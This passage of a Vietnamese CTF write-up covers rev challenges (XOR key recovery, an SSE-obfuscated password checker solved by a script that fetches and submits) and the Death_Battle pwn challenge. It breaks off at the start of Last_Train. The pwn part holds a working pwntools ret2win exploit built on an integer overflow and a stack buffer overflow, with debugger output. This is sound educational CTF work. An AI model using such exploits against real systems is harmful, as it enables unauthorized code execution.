Quan trọng hơn là function `quantum_entropy_layer`.

```c
byte quantum_entropy_layer(byte param_1,uint param_2)

{
  byte bVar1;
  byte bVar2;
  byte local_10;
  // wtf is mba_xor_3
  bVar1 = (byte)(param_2 << 3) ^ (char)param_2 * 'E' + 0x1fU;
  bVar2 = mba_xor_3(param_1,bVar1);
  local_10 = bVar2 >> 5 | bVar2 * '\b';
  if ((param_2 * (param_2 + 1) & 1) == 0) {
    local_10 = local_10 + 0x5a;
  }
  else {
    local_10 = mba_xor_3(~local_10,(char)param_2 * '\r');
  }
  bVar2 = mba_xor_3((local_10 + 0xa6) * ' ' | (byte)(local_10 + 0xa6) >> 3,
                    (&MASTER_KEY)[(int)(param_2 & 3)]);
  bVar1 = mba_xor_3(bVar2,bVar1);
  return bVar1;
}
```

Ok woaw. Check thử `mba_xor_3` cái đã.

```c
byte mba_xor_3(byte param_1,byte param_2)

{
  return param_1 & ~param_2 | ~param_1 & param_2;
}
```

Với ai không rớt Nhập môn mạch số thì `mba_xor_3` thực chất chỉ là XOR: `AB̅ + A̅B = A ⊕ B`

Từ đó ta có thể đơn giảm hàm `quantum_entropy_layer` lại:

```c
char quantum_entropy_layer(char p1, uint p2) {
  char v1 = (p2 << 3) ^ p2 * 69 + 31;
  char v2 = p1 ^ v1;
  char t = v2 >> 5 | v2 << 3;

  t += 90; // do (p2 * (p2 + 1) & 1) == 0 luôn đúng vì (lẻ * chẵn) & 1 luôn ra 0
  char x = t + 166;
  v2 = (x << 5 | x >> 3) ^ MASTER_KEY[p2 & 3];
  v1 = v2 ^ v1;
  return v1;
}
```

Rồi chúng ta có thể dễ dàng viết lại hàm `quantum_entropy_layer` bằng python để rùa ra `MASTER_KEY[0]`, `MASTER_KEY[1]` và `MASTER_KEY[2]` (tương đường `W1{`).

(Lưu ý họ dùng char (1 byte) nên phải `& 0xFF` và uint (4 bytes) nên phải `& 0xFFFFFFFF`).

```py
ENCRYPTED_BLOB = [0x44, 0x06, 0x39, 0x25, 0x66, 0x5a, 0x2b, 0x07, 0x7c, 0x42, 0x31, 0x36, 0x67, 0x40, 0x2b, 0x05, 0x7a, 0x50, 0x2a, 0x1d, 0x4c, 0x41, 0x23, 0x05, 0x76, 0x59, 0x36, 0x00, 0x7d, 0x52, 0x3f]
MASTER_KEY = [0, 0, 0, 0]
def quantum_entropy_layer(p1, p2):
    p1 &= 0xFF                                # Do byte là... 1 byte (4 bits)
    p2 &= 0xFFFFFFFF                          # Do uint là 4 bytes (32 bits)
    v1 = ((p2 << 3) ^ (p2 * 69 + 31)) & 0xFF  # v1 là 1 byte (4 bits)
    v2 = p1 ^ v1                              # v2 là 1 byte (4 bits)

    t = ((v2 >> 5) | (v2 << 3)) & 0xFF        # t là 1 byte (4 bits)
    t = (t + 90) & 0xFF

    x = (t + 166) & 0xFF                      # x là 1 byte (4 bits)
    v2 = (((x << 5) | (x >> 3)) & 0xFF) ^ MASTER_KEY[p2 & 3]
    v1 = v2 ^ v1
    return v1 & 0xFF

check1 = check2 = check3 = False
for i in range(0, 500): # Cứ đại đại, đủ to để dùng
    if not check1:
        if quantum_entropy_layer(ord('W'), 0) == ENCRYPTED_BLOB[0]:
            check1 = True
        else:
            MASTER_KEY[0] = i
    if not check2:
        if quantum_entropy_layer(ord('1'), 1) == ENCRYPTED_BLOB[1]:
            check2 = True
        else:
            MASTER_KEY[1] = i
    if not check3:
        if quantum_entropy_layer(ord('{'), 2) == ENCRYPTED_BLOB[2]:
            check3 = True
        else:
            MASTER_KEY[2] = i

print(MASTER_KEY)
```

Ra được `MASTER_KEY = [19, 55, 66, 0]`, phần `MASTER_KEY[3]` thì chưa biết nên mình phải chạy bruteforce thử.

Test thử ngược lại `quantum_entropy_layer(ENCRYPTED_BLOB[0], 0)` thì ta thấy nó ra đúng `W`, `quantum_entropy_layer(ENCRYPTED_BLOB[1], 1)` cũng ra `1` và `quantum_entropy_layer(ENCRYPTED_BLOB[2], 2)` cũng ra `{`.

Từ đó thấy được nó chỉ là `ENCRYPTED_BLOB[index] ^ MASTER_KEY[index & 3] = flag[index]`.

```py
ENCRYPTED_BLOB = [0x44, 0x06, 0x39, 0x25, 0x66, 0x5a, 0x2b, 0x07, 0x7c, 0x42, 0x31, 0x36, 0x67, 0x40, 0x2b, 0x05, 0x7a, 0x50, 0x2a, 0x1d, 0x4c, 0x41, 0x23, 0x05, 0x76, 0x59, 0x36, 0x00, 0x7d, 0x52, 0x3f]
MASTER_KEY = [19, 55, 66, 0]
for i in range(0, 500): # Tiếp tục chọn đủ to để dùng
    MASTER_KEY[3] = i
    for e in range(0, len(ENCRYPTED_BLOB)):
        print(chr(ENCRYPTED_BLOB[e] ^ MASTER_KEY[e & 3]), end='')
    print()
```

Và rồi sau đó check trong đống output đó có cái nào đọc được không...

```sh
W1{CumiaousPtwicigh{_vacentfne}
W1{Bumi`ousQtwibighz_vabentgne}
W1{Mumioous^twimighu_vamenthne}
W1{Luminous_twilight_valentine} <------------------ # elite ball knowledge
W1{Oumimous\twioighw_vaoentjne}
W1{Numilous]twinighv_vanentkne}
W1{IumikousZtwiiighq_vaientlne}
```

Flag là `W1{Luminous_twilight_valentine}`

### Trivia

Ok thật lòng với các bạn lúc drop hint trong Discord về tại sao lại nhiều XOR vậy thì mình mới rùa ra cái: `ENCRYPTED_BLOB[index] ^ MASTER_KEY[index & 3] = flag[index]`.

Ở đó mình thật sự không nghĩ ra được gì hết (vì mình thật sự ghi ra bit của nó để so sánh xem như thế nào), nhưng luck always beats skill nên may mắn rùa ra được :>

# ========== Pwn ==========

Không bài nào hết...

# II) Phần làm tiếp ở nhà

# ========== Rev ==========

## EzRev

**Challenge**: Download the challenge at /chall and submit your answer at /submit. A tick is 30 seconds long, but what changes between ticks?

**Author**: ryou

---

Bài này đặc biệt hơn là file ELF `chall` được gửi qua `http`, và đọc đề thì cũng dễ dàng nhận ra được rằng tất cả đều có lý do...

Có lẽ `ghidra` không nhận dạng được các [SSE2](https://en.wikipedia.org/wiki/List_of_x86_SIMD_instructions#SSE2_instructions) nên nó nổ tung với 367 cái local variables, với bài này mình chuyển qua `ida`.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __m128i v3; // xmm1
  __m128i v4; // xmm2
  char v5; // r8
  char v6; // di
  char *v7; // rdx
  __m128i v8; // xmm0
  __m128i v9; // xmm0
  __m128i v10; // xmm0
  char v11; // cl
  unsigned int v12; // eax
  __m128i v13; // xmm0
  __m128i v14; // xmm0
  __m128i v15; // xmm0
  int v16; // ebx
  __m128i v18; // xmm0
  __m128i v19; // xmm0
  __m128i v20; // xmm0
  __m128i v21; // [rsp+0h] [rbp-88h] BYREF
  __m128i v22; // [rsp+10h] [rbp-78h]
                          ^
                          |
                  // blah blah blah

  setvbuf(stream: stdout, buf: nullptr, modes: 2, n: 0);
  puts(s: "Please enter correct password to retrieve the flag!");
  if ( fgets(s: v21.m128i_i8, n: 128, stream: stdin) == nullptr )
    return 1;
                  // v21 = userInput
                           |
                           v
  v21.m128i_i8[strcspn(s: v21.m128i_i8, reject: "\n")] = 0;
  if ( strlen(s: v21.m128i_i8) != 32 ) <------ // v21.length() == 32
  {
    puts(s: "Wrong length dude");
    return 1;
  }
  v3 = v21; <--------- // v3 = userInput
  v4 = v22;
  v5 = 0;
  v6 = 0;
  v7 = (char *)&ops; <--------- // string named ops
  do
  {
    v11 = *v7;
    v12 = (unsigned __int8)v7[1];
    if ( *v7 == 2 )
    {
      v18 = _mm_cvtsi32_si128(v12);
      v19 = _mm_unpacklo_epi8(v18, v18);
      v20 = _mm_shuffle_epi32(_mm_unpacklo_epi16(v19, v19), 0);
                            ^
                            |
                // Bịp để bị tốn thời gian
                // không có làm thay đổi gì
                // quan trọng đâu
      v3 = _mm_add_epi8(v3, v20); <---- // _mm_add_epi8 là v3[đầu -> đuôi] += v20
      v4 = _mm_add_epi8(v4, v20); <---- // Không biết v4 làm gì
    }
    else if ( v11 == 3 )
    {
      v13 = _mm_cvtsi32_si128(v12);
      v14 = _mm_unpacklo_epi8(v13, v13);
      v15 = _mm_shuffle_epi32(_mm_unpacklo_epi16(v14, v14), 0);
                            ^
                            |
                // Bịp để bị tốn thời gian
                // không có làm thay đổi gì
                // quan trọng đâu
      v3 = _mm_sub_epi8(v3, v15); <---- // _mm_sub_epi8 là v3[đầu -> đuôi] -= v15
      v4 = _mm_sub_epi8(v4, v15); <---- // Không biết v4 làm gì
    }
    else
    {
      if ( v11 != 1 ) <-------- // Không thể xảy ra, do các address chẵn luôn = [1, 3]
        goto LABEL_7;
      v8 = _mm_cvtsi32_si128(v12);
      v9 = _mm_unpacklo_epi8(v8, v8);
      v10 = _mm_shuffle_epi32(_mm_unpacklo_epi16(v9, v9), 0);
                            ^
                            |
                // Bịp để bị tốn thời gian
                // không có làm thay đổi gì
                // quan trọng đâu
      v3 = _mm_xor_si128(v3, v10); <---- // _mm_sub_epi8 là v3[đầu -> đuôi] ^= v10
      v4 = _mm_xor_si128(v4, v10); <---- // Không biết v4 làm gì
    }
    v5 = 1; <---------------------------------------------------------------------------------------------------|
    v6 = 1; <-----------------------------------------------------------------------------------------------|   |
LABEL_7:                                                                                                    |   |
    v7 += 2; <------- /* Thấy được là dòng for này đi i += 2 */ --------------------------------|           |   |
  }                                                                                             |           |   |
                  /* ops.length() */                                                            |           |   |
                          |                                                                     |           |   |
                          v                                                                     v           |   |
  while ( (char *)&ops + 68 != v7 ); <------- /* Nghĩa là for (uint i = 0; i < ops.length(); i += 2) */     |   |
  if ( v5 != 0 ) <---- /* Always true from v5 = 1 */ -------------------------------------------------------|   |
    v22 = v4;                                                                                                   |
  if ( v6 != 0 ) <---- /* Always true from v6 = 1 */ -----------------------------------------------------------|
    v21 = v3;
  v16 = memcmp(s1: &v21, s2: &expected, n: 0x20u); <------ // Basically v16 = (userInput == expected)
                                 ^
                                 |
                      // string named expected
  if ( v16 != 0 )
  {
    puts(s: "Wrong! Try harder");
    return 1;
  }
  puts(s: "Correct, enjoy your flag");
  return v16;
}
```

Từ trong code ta thấy một cái pattern rất thú vị, đó là `ops[chẵn]` từ `[1, 3]` còn `ops[lẻ]` là một số 1 byte (8 bits). Có thể thấy rõ hơn qua hex của `ops`.

![ops pattern](./EzRev_pattern.png)

Và từ các dòng `if` trên, ta có thể thấy với `for(int i = 0; i < ops.length(); i += 2)`:
- `ops[i] == 1`: `userInput[0 -> userInput.length() - 1] ^= ops[i + 1]`
- `ops[i] == 2`: `userInput[0 -> userInput.length() - 1] += ops[i + 1]`
- `ops[i] == 3`: `userInput[0 -> userInput.length() - 1] -= ops[i + 1]`

Cái string `expected` chính là cái `userInput` sau khi tính toán xong với `ops`.

Ok, vậy ta sẽ reverse lại logic của bài này. Nó đi từ `0 -> ops.length() - 1` với `index += 2` thì ta đi từ `ops.length() - 2 -> 0` với `index -= 2`. Ở `ops[index] == 2` nó cộng thì ta trừ, ở `ops[index] == 3` nó trừ thì ta cộng. Nó lấy input là `userInput` để đi xuống thì ta lấy input là `expected` để đi lên.

Nhưng mà bài này có một điều đặc biệt (và có lẽ mình đã dành quá nhiều thời gian để tìm cách giải quyết điều đặc biệt này...) là nó **độ dài `ops` và `expected` thay đổi mỗi tick (30 giây)**, đòi hỏi là ta phải nộp password cho nó trước khi timer đi từ 30 xuống 0.

Ban đầu mình làm như cách mình thường làm, cứ chill chill copy hex của từ `ida` rồi ném vào script python để chạy, nhưng mà làm vậy luôn luôn lố 30 giây, nên ta phải làm tất cả mọi thứ trong script python luôn cho kịp.

```py
from elftools.elf.elffile import ELFFile
import requests
import os

WHERE = "YOUR HTTP"
os.system(f"wget {WHERE}/chall")

def get_symbol_bytes(symbol):
    f = open("./chall", "rb")
    e = ELFFile(f)

    symtab = e.get_section_by_name(".symtab")
    syms = symtab.get_symbol_by_name(symbol)
    sym = syms[0]
    offset = next(e.address_offsets(sym["st_value"]), None)

    f.seek(offset)
    return f.read(sym["st_size"])

ops = get_symbol_bytes("ops")
expected = get_symbol_bytes("expected")
ops_int = list(ops)
expected_int = list(expected)

for i in range(len(ops_int) - 2, -1, -2):
    ops_type = ops_int[i]
    ops_num = ops_int[i + 1]
    for e in range(0, len(expected_int)):
        if ops_type == 1:     # XOR -> just XOR lol
            expected_int[e] = (expected_int[e] ^ ops_num) & 0xFF # Đừng quên 1 byte
        elif ops_type == 2:   # ADD -> SUB
            expected_int[e] = (expected_int[e] - ops_num) & 0xFF # Đừng quên 1 byte
        else:                 # SUB -> ADD
            expected_int[e] = (expected_int[e] + ops_num) & 0xFF # Đừng quên 1 byte

payload = bytes(expected_int)
response = requests.post(url=f"http://{WHERE}/submit", data=payload)
print(response.text)
```

Vậy là ngon luôn: `W1{http_server_is_a_great_way_to_send_chall_isnt_it??!}`

### Note

[_mm_add_epi8](https://www.intel.com/content/www/us/en/docs/intrinsics-guide/index.html#text=_mm_add_epi8&ig_expand=7112,6600,107), [_mm_sub_epi8](https://www.intel.com/content/www/us/en/docs/intrinsics-guide/index.html#text=_mm_sub_epi8&ig_expand=7112,6600), [_mm_xor_si128](https://www.intel.com/content/www/us/en/docs/intrinsics-guide/index.html#text=_mm_xor_si128&ig_expand=7112).

### Trivia

Mình có lẽ không bao giờ có thể quay trở lại `ghidra` sau khi dùng `ida`, it's just so much better...

# ========== Pwn ==========

## Death_Battle

**Challenge**: The crowd is roaring. Your story begins now.

**Author**: Zac

---

Như thường lệ, một file tar `death_battle.tar`, `tar -xf` ta được một ELF `arena`.

Điều quan trọng nhất trong pwn là cho nó permission (qua `chmod`) và `checksec` để xem có thể tấn công theo cách nào.

```sh
$ chmod 777 ./arena
$ checksec ./arena
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Interesting, ta thấy được:
- `amd64`: address là 8 bytes, stack-alignment là 16 bytes.
- `Partial RELRO (Relocation Read-Only)`: Kiểm soát các address trong `GOT` (Global Offset Table, chứa addresses đến các functions) có được viết lên không, partial nghĩa là `.got.plt` có thể được viết lại.
- `No canary found`: Giá trị random được đặt gần `RIP` (return address) để kiểm tra có bị buffer overflow không, không có canary là không có lớp bảo vệ này.
- `NX (No-Execute) enabled`: chặn việc chạy shellcode trong memory (NOPsled + shellcode in the big 26 🥀).
- `No PIE (Position Independent Executable)`: nghĩa là addresses của các hàm là cố định (**Very important!!!**)
- `Not Stripped`: tên của gần như tất cả các symbols, functions và variables đều giữ nguyên.

Có được những thông tin đó sẽ giúp ta định hình được hướng tấn công sau khi phân tích mã nguồn, giờ vào `ghidra`.

```c
undefined8 main(void)

{
  uint local_18; <------------ // THÔNG_TIN_NGƯỜI_CHƠI
  undefined2 local_14;
  undefined2 local_12;
  undefined8 *local_10;
  
  setvbuf(stdin,(char *)0x0,2,0);
  setvbuf(stdout,(char *)0x0,2,0);
  local_18 = 0;
  local_14 = 0;
  local_12 = 0;
  puts("========================================");
  puts("          DEATH BATTLE          ");
  puts("========================================");
  puts("Defeat two opponents, claim your reward, and enter the archive.");
  local_10 = (undefined8 *)choose_hero();
  tournament((int *)&local_18,local_10);
  seal_shop(&local_18);
  archive((long)&local_18);
  puts("The tournament is over.");
  return 0;
}
```

Khi xem qua phần `choose_hero` và `tournament`, ta thấy chúng không có gì đặc sắc lắm (do không có bug gì để tấn công). Nó chủ yếu chỉ để game hoạt động thôi.

Có cái `tournament` luôn cho người chơi **5000 gold** sau khi hoàn thành và trong `tournament` có phần trong hàm `battle` khá là thú vị...

```c
void battle(long param_1,undefined8 *param_2,undefined8 param_3,uint param_4,int param_5)
{
  int iVar1;
  uint local_34;
  int local_10;
  uint local_c;
  
  local_c = *(uint *)(param_2 + 1);
  printf("\n=== BATTLE %u: %s ===\n",(ulong)(*(ushort *)(param_1 + 6) + 1),param_3);
  local_34 = param_4;
LAB_00401423:
  do {
    if ((int)local_34 < 1) {
      *(short *)(param_1 + 6) = *(short *)(param_1 + 6) + 1; <------------------------ // See!!!!
                      ^
                      |
/*    biến này tăng 1 sau khi chiến thắng 1 trận,
      vì có 2 trận nên nó luôn bằng 2.
      => THÔNG_TIN_NGƯỜI_CHƠI.SỐ_QUÁI_GIẾT = 2      */

      // Anything below here is useless
                      |
                      v
      printf("%s has been defeated.\n",param_3);
      return;
    }
    printf("%s HP: %d | %s HP: %d\n",*param_2,(ulong)local_c,param_3,(ulong)local_34);
    puts("1) Attack");
    puts("2) Defend");
    printf("> ");
    fflush(stdout);
    iVar1 = __isoc99_scanf(&DAT_004020f2,&local_10);
    if (iVar1 != 1) {
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    if (local_10 == 1) {
      local_34 = local_34 - *(int *)((long)param_2 + 0xc);
      if (0 < (int)local_34) {
        local_c = local_c - param_5;
      }
      puts("You attack!");
    }
    else {
      if (local_10 != 2) {
        puts("The monster keeps its distance.");
        goto LAB_00401423;
      }
      local_c = local_c - param_5 / 3;
      puts("You defend and wait for an opening.");
    }
    if ((int)local_c < 1) {
      puts("You have been defeated.");
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
  } while( true );
}
```

Đi tiếp đến `seal_shop`.

```c
void seal_shop(uint *param_1)

{
  bool bVar1;
  int iVar2;
  undefined7 extraout_var;
  uint local_14;
  undefined8 local_10;
  
  local_10 = 0;
  puts("\n=== STEWARD\'S SHOP ===");
  printf("Gold: %u | Seals: %u\n",(ulong)*param_1,(ulong)(ushort)param_1[1]);
  puts("The steward offers tournament seals.");
  puts("How many seals do you want to purchase? (1-40)");
  printf("> ");
  fflush(stdout);
  iVar2 = __isoc99_scanf(&DAT_004020f2,&local_14);
  if (iVar2 != 1) {
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  if ((local_14 == 0) || (0x28 < local_14)) { <----------------------- // Phải chọn 1 <= seal <= 40
    puts("The steward refuses that quantity.");
  }
  else {
    record_order((undefined2 *)&local_10,(long)param_1,(short)local_14); <--- // record_order(THÔNG_TIN_MUA_BÁN, THÔNG_TIN_NGƯỜI_CHƠI, SỐ_SEAL_MUỐN_MUA)
    bVar1 = settle_order(param_1,(long)&local_10); <------------------------- // settle_order(THÔNG_TIN_NGƯỜI_CHƠI, THÔNG_TIN_MUA_BÁN)
    if ((int)CONCAT71(extraout_var,bVar1) == 0) {
                          ^
                          |
      /*  Really stupid way to do a bool check,
          nó ghép 0000000 với 1 biến bool để xem 
          là 00000000 (false) hay 00000001 (true)   
          wtf ghidra                                */
      puts("You do not have enough gold.");
    }
    else {
      puts("The steward stamps your order and hands over the seals.");
    }
  }
  return;
}
```

Ta xem qua `record_order`

```c
void record_order(undefined2 *param_1,long param_2,short param_3)
                                ^             ^             ^
                                |             |             |
                    /* THÔNG_TIN_MUA_BÁN */   |             |
                                /* THÔNG_TIN_NGƯỜI_CHƠI */  |
                                                  /* SỐ_SEAL_MUỐN_MUA */
{
  int iVar1;
                                                                 // Hàm market_rate chỉ là SỐ_QUÁI_GIẾT * 900 + 0x4b0
  iVar1 = market_rate(param_2); <------------------------------- // mà SỐ_QUÁI_GIẾT như mình đã chứng minh trên luôn bằng 2
                                                                 // => iVar1 = 2 * 900 + 1200 = 3000

  *param_1 = 0x31; <-------------------------------------------- // THÔNG_TIN_MUA_BÁN.BULLSHIT1 = 49, không biết cái này để làm gì
  param_1[1] = param_3; <--------------------------------------- // THÔNG_TIN_MUA_BÁN.SEAL = SỐ_SEAL_MUỐN_MUA
  param_1[2] = (short)iVar1 * param_3; <------------------------ // THÔNG_TIN_MUA_BÁN.GIÁ_SEAL = 3000 * SỐ_SEAL_MUỐN_MUA
  param_1[3] = *(short *)(param_2 + 6) * 0x101 + param_3; <----- // THÔNG_TIN_MUA_BÁN.BULLSHIT2 = 2 * 257 + SỐ_SEAL_MUỐN_MUA, useless?
                                ^
                                |
            // THÔNG_TIN_NGƯỜI_CHƠI.SỐ_QUÁI_GIẾT
  return;
}
```

Đến hàm `settle_order` thì ta mới thấy có bug.

```c
bool settle_order(uint *param_1,long param_2)
                          ^             ^
                          |             |
            /* THÔNG_TIN_NGƯỜI_CHƠI */  |
                            /* THÔNG_TIN_MUA_BÁN */
{
  bool bVar1;
  
  bVar1 = (uint)*(ushort *)(param_2 + 4) <= *param_1;
                                          ^
                                          |
        /*    THÔNG_TIN_MUA_BÁN.GIÁ_SEAL <= THÔNG_TIN_NGƯỜI_CHƠI.GOLD
          <=> 3000 * SỐ_SEAL_MUỐN_MUA    <= 5000                      */          
  if (bVar1) { <--------------------------------------------------------------- // Cần true để activate mấy cái dưới đây
    *param_1 = *param_1 - (uint)*(ushort *)(param_2 + 4); <-------------------- // THÔNG_TIN_NGƯỜI_CHƠI.GOLD = gold còn lại sau khi mua
    *(short *)(param_1 + 1) = (short)param_1[1] + *(short *)(param_2 + 2); <--- // THÔNG_TIN_NGƯỜI_CHƠI.SEAL = THÔNG_TIN_MUA_BÁN.SEAL = SỐ_SEAL_MUỐN_MUA
  }

  return bVar1;
}
```

Do you see it?!?! Cái bug ở ngay trong `settle_order`! `ushort` chỉ có 16 bits, tối đa từ [0, 65535], mà khi một số `usigned` bị overflow thì nó sẽ quay về 0.

Vì vậy ta chỉ cần tìm `(SỐ_SEAL_MUỐN_MUA * 3000) MOD 65536 <= 5000`.

Nhưng mà cần bao nhiều seal cơ á? Ngay trong function `archive` cuối cùng.

```c
void archive(long param_1)

{
  undefined1 local_58 [76];
  int local_c;
  
  puts("\n=== THE CHAMPION\'S ARCHIVE ===");
  printf("Seals: %u / 20\n",(ulong)*(ushort *)(param_1 + 4));
  if (*(ushort *)(param_1 + 4) < 0x14) { <------------- // Tối thiểu 20 seals
    puts("The archive remains sealed.");
  }
  else {
    puts("The archive opens.");
    puts("Write your champion\'s inscription:");
    fflush(stdout);
    do {
      local_c = getchar();
      if (local_c == 10) break;
    } while (local_c != -1);
    fread(local_58,1,0x68,stdin); <------------------- // local_58[76] mà nhận 104 bytes là thấy bị buffer overflow rồi.
    puts("Your inscription has been recorded.");
  }
  return;
}
```

Với `SỐ_SEAL_MUỐN_MUA = 22` thì `(SỐ_SEAL_MUỐN_MUA * 3000) MOD 65536 == 464 <= 5000` và cũng đủ số seals tối thiểu.

Đồng thời trong `ghidra` ta cũng thấy một hàm vô cùng trùng hợp với mong muốn của chúng ta (how surprising!!!)

![woawwww](./death_battle_woawi.png)

Giờ `pwntools` overflow `ret2win` để lấy flag thôi.

Nhưng trước hết ta xem cần bao nhiêu padding để bắt đầu overflow.

```sh
$ pwndbg ./arena

...

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
^C
Program received signal SIGINT, Interrupt.
__internal_syscall_cancel (a1=<optimized out>, a2=<optimized out>, a3=<optimized out>, a4=a4@entry=0x0,
    a5=a5@entry=0x0, a6=a6@entry=0x0, nr=0x0) at ./nptl/cancellation.c:44
⚠️ warning: Source file is more recent than executable.
44            return result;
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA

...

────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> cyclic 200 <------------------- # Tạo cyclic
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
pwndbg> c
Continuing.
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
Your inscription has been recorded.

Program received signal SIGSEGV, Segmentation fault.
0x0000000000401789 in archive ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA

...

───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffd958 ◂— 'waaaxaaayaaazaab@ @' <-------------------------------- # Overflowed right here!!
01:0008│     0x7fffffffd960 ◂— 'yaaazaab@ @'
02:0010│     0x7fffffffd968 —▸ 0x402040 (heroes) —▸ 0x402020 ◂— 'Sun Wukong'
03:0018│     0x7fffffffd970 —▸ 0x7fffffffda98 —▸ 0x7fffffffdd84 ◂— '/home/redlotus/wannagame/deathbattle/arena'
04:0020│     0x7fffffffd978 —▸ 0x7ffff7dd7fba (__libc_start_call_main+122) ◂— mov edi, eax
05:0028│     0x7fffffffd980 —▸ 0x7fffffffda50 ◂— 0
06:0030│     0x7fffffffd988 —▸ 0x40178a (main) ◂— push rbp
07:0038│     0x7fffffffd990 ◂— 0x1f7fc6000
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0 0x401789           archive+175
   1 0x6161617861616177
   2 0x6261617a61616179
   3 0x402040           heroes
   4 0x7fffffffda98
   5 0x7ffff7dd7fba     __libc_start_call_main+122
   6 0x7ffff7dd80d7     __libc_start_main+135
   7 0x4010f1           _start+33
────────────────────────────────────────────────────[ LAST SIGNAL ]─────────────────────────────────────────────────────
Program received signal SIGSEGV (fault address: 0x0).
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

...

pwndbg> cyclic -l waaaxaaayaaazaab <------------------- # Check cyclic
Finding cyclic pattern of 4 bytes: b'waaa' (hex: 0x77616161)
Found at offset 88
```

Ok 88 random bytes. Giờ test thử thôi.

```py
from pwn import *

e = ELF("./arena")
io = process(e.path)

win = p64(e.symbols['win'])
payload = b'A' * 88 + win

# Phần này để chơi qua game
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')

# Mua seals
io.sendlineafter(b'> ', b'22')

# W
io.sendline(payload)

io.interactive()
```

```sh
$ python3 p.py
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Loaded 5 cached gadgets for './arena'
[+] Starting local process '/home/redlotus/wannagame/deathbattle/arena': pid 143568
[*] Switching to interactive mode
The steward stamps your order and hands over the seals.

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
$  
```

Huh? Stuck?

Hmm...

...

...

...

OH WAIT. Ở phía trên mình đã có nhắc đến việc `amd64` có stack-alignment là 16 bytes, trong khi đó address của `win` chỉ có 8 bytes.

Chúng ta chỉ đơn giản thêm 1 cái `ret` (8 bytes) vào là xong.

```py
from pwn import *

e = ELF("./arena")
r = ROP(e)
io = process(e.path)

win = p64(e.symbols['win'])
ret = p64(r.ret.address)
payload = b'A' * 88 + ret + win

# Phần này để chơi qua game
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')

# Mua seals
io.sendlineafter(b'> ', b'22')

# W
io.sendline(payload)

io.interactive()
```

```sh
$ python3 p.py
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Loaded 5 cached gadgets for './arena'
[+] Starting local process '/home/redlotus/wannagame/deathbattle/arena': pid 144693
[*] Switching to interactive mode
The steward stamps your order and hands over the seals.

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
Your inscription has been recorded.

[+] The champion's seal has been accepted.
[+] Welcome to the hidden arena.
$  
```

Let's gooo, giờ ta chỉ cần thay `io = remote(HOST, PORT)` nữa thôi là lấy được flag rồi. Cái `HOST` và `PORT` này thì tùy người nên mình sẽ ngừng ở đây.

Flag: `W1{th3_l4st_ch4mp10n_st4nds}`

### Note

Nhớ `cd ..` vài lần vì flag không có trong directory hiện tại.

### Trivia

Bài đầu tiên mình làm, và dành 4 tiếng for nothing...

Lúc đó mình thấy do nó phải >= 20 nên mình cứ ghi 20 vào, haizz, nếu lúc đó kỹ hơn chút thì có khi ngon rồi...

Với lại lúc mình làm lại mình cũng không thấy cái bug với `ushort` đâu :))). Mình thật ra bruteforce bằng cách thử từng số từ 20 -> 40 để xem có được cái nào không, sau đó thấy được nên mới nhìn kỹ lại mấy cái này.

## Last_Train

**Challenge**: The station is closing. Leave one final note before the last train departs.

**Author**: Zac

---

Một file tar `last_train.tar`, khi `tar -xf` ra ta được một ELF `chall`.

Welp, `chmod` và `checksec` cái.

```sh
$ chmod 777 ./chall
$ checksec ./chall
[*] '/home/redlotus/wannagame/pwn/train/chall'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

Có hết tất cả luôn... ít nhất không bị `Stripped`, nên ta thấy có 3 functions chính: `main`, `valid_note` và `read_exact`.

Để xem thử hàm `main`.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4; // [rsp+Fh] [rbp-1A1h] BYREF
  char src[80]; // [rsp+10h] [rbp-1A0h] BYREF
  char s[328]; // [rsp+60h] [rbp-150h] BYREF
  unsigned __int64 v7; // [rsp+1A8h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  v4 = 0;
